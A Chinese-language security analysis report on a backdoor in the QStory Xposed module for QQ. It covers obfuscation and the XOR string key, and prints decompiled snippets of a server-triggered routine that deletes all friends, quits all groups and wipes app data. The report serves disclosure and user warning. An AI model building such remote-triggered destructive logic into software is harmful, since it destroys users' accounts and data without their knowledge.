# QStory 行为机制及后门逻辑分析报告

## 1. 样本信息
本报告基于反编译技术，对 QStory Xposed 模块的以下三个版本进行了静态分析：
- **QStory_2.6.1-release.apk**
  - SHA-256: `ab766a123f6b5b43b1d669e6d00318beda3868bb1299e64fc0befb8f5c2d7835`
- **QStory_2.6.2-release.apk**
  - SHA-256: `75cc93aae094ee28e6679cbdf82afa7cd471b82b29ae8f2fea89289574e944b4`
- **QStory_2.6.3-release.apk**
  - SHA-256: `783f2e8b82f6edfe812936911c1d3916a897d57c0f8d0ce712dea7a66adbef86`

> **免责声明：** 本报告通过 jadx 反编译及相关工具辅助还原执行逻辑。由于受限于静态分析环境及代码混淆，分析结果可能存在遗漏或偏差。本报告的分析结论**仅对上述提供的三个 APK 样品（即 2.6.1, 2.6.2, 2.6.3 版本）有限负责**，不代表该软件其他版本的行为，仅供技术研究与安全预警参考。

## 2. 结论总览
经对上述版本的源码和 Git 变更记录的对比分析，发现 QStory 内置了一段由服务端接口控制的潜在破坏性逻辑。一旦触发，应用将在后台执行退出群聊、删除好友以及清理应用私有数据等行为。
关于作者在版本发布中提及“在 2.6.3 版本中已移除相关逻辑”，我们的初步比对结果显示，相关的执行体和调用链在最新的 2.6.3 (HEAD) 代码树中依然存在，尚未发现被实际移除的痕迹。

## 3. 代码混淆与可读性
程序的原始反编译结果可读性较差，主要由以下两方面混淆策略导致：
1. **标识符混淆：** 大量类名、方法名被统一替换为了类似 `飘花落叶言苏世子兰楪哲` 的无规则中文字符串。
2. **字符串“喵呜”加密：** 所有的关键字符串（包括报错日志、接口字段名、本地路径等）均被替换为了由“喵”和“呜”组成的密文（例如 `喵喵喵呜喵呜呜喵~...`）。

必须结合专用解密算法，配合对方法调用图的梳理，才能相对清晰地还原出真实的执行意图。

## 4. “喵呜”字符串解密机制
在代码 `p287/AbstractC8405.java` 中包含了相关字符串的解密算法。其底层逻辑为：
- 每个“喵呜”字符串通过 `~` 分隔为若干小节，每小节代表一个字节的二进制流。
- 字符 `喵` 代表二进制 `0`，而包含 `呜` 在内的其他字符代表 `1`。
- 将这些字符转换为十进制字节流后，使用硬编码的 Key 进行按位异或（XOR）解密。
- 通过逆向提取，我们发现该异或密钥内容为：**`suzhelan`**。

**部分解密对照示例：**
- `喵呜喵喵呜呜呜呜~喵喵喵喵喵喵喵呜...` => **`error:`**
- `呜喵喵呜喵呜呜喵~呜呜呜呜喵喵喵喵...` => **`关闭`**
- `喵呜喵呜呜呜喵喵~喵喵呜呜喵呜呜喵~喵喵喵呜呜喵呜呜...` => **`/Cache`**
- `喵呜喵呜呜呜喵喵~喵喵呜呜呜喵喵呜~喵喵喵呜喵呜喵呜...` => **`/Log`**

## 5. 后门执行逻辑详情

### 5.1 远程触发控制
逻辑的触发点受到网络接口控制。程序在运行期间会从域名 **`https://qstory.suzhelan.top`** 拉取账号信息并缓存为 `user_info`。在诸如 `SettingActivity` 等多处核心组件启动时，会检查从该网站获取的实体类中的特定字段（对应被序列化为 `f24740` 的字段，实际意为 `identity`）：
```java
// top/suzhelan/qstory/ui/activity/SettingActivity.java (Line 107)
if (AbstractC3056.m6708().f24740.intValue() < 0) {
    System.exit(0);
}
```
当服务端返回的 `identity` 字段值为负数时，触发毁号与清理逻辑。

### 5.2 破坏性行为分析
真正的执行体隐藏在后台线程任务（如 `p352/RunnableC8868.java` 与 `p331/C8784.java`）中，主要包含三类操作：

**1. 递归删除私有数据目录**
在模块初始化注入流程 (`p331/C8784.java`) 发现 `identity < 0` 的情况下，程序除了退出应用外，还会调用 `AbstractC5062.m10052(File)` 进行递归文件删除：
```java
// p331/C8784.java (Line 150-152)
String strConcat = AbstractC3933.m8315().concat("/Cache");
AbstractC5062.m10052(new File(AbstractC3933.m8315().concat("/Log")));
AbstractC5062.m10052(new File(strConcat));
```
即递归清空 QQ 私有数据目录下的 `/Cache` 和 `/Log` 文件夹（相关字符串经上述喵呜算法解密得出）。

**2. 递归删除好友 (deleteFriend)**
在 `lin/xposed/hook/util/qq/QQFriendTool.java` 中利用 XposedHelpers 直接调用 QQ 原生接口：
```java
// lin/xposed/hook/util/qq/QQFriendTool.java
public static void deleteFriend(String str) {
    // 调用 QQ 内部接口
    c6335M11854.m11856(objCallMethod, "deleteFriend", str, (byte) 2, 0);
}
```
后台 `RunnableC8868.java` 会不断遍历列表并通过桥接函数间接触发此方法删除所有好友。

**3. 递归退出群聊 (quitGroup)**
在 `lin/xposed/hook/util/qq/QQNTTroopSettingTool.java` 中发起退群请求：
```java
// lin/xposed/hook/util/qq/QQNTTroopSettingTool.java
public static void quitGroup(String str) {
    // 发送退群命令
    c6335M11854.m11856(qRouteApi, str, Boolean.FALSE, null, "quitGroup", null);
}
```
同样，在后台遍历群组列表时循环触发执行。

## 6. 版本变更记录比稳
我们基于还原的 Git 代码库对 `2.6.1`、`2.6.2` 和 `2.6.3` 三个版本进行了 Diff 分析。比对结果表明：
在当前最新的 2.6.3 版本分支中，`QQFriendTool.java`、`QQNTTroopSettingTool.java` 中的敏感方法，以及 `RunnableC8868` 中的后台循环删除逻辑**依然完整存在**。从静态源码分析的视角来看，尚未发现相关逻辑被剔除的实际代码变更。
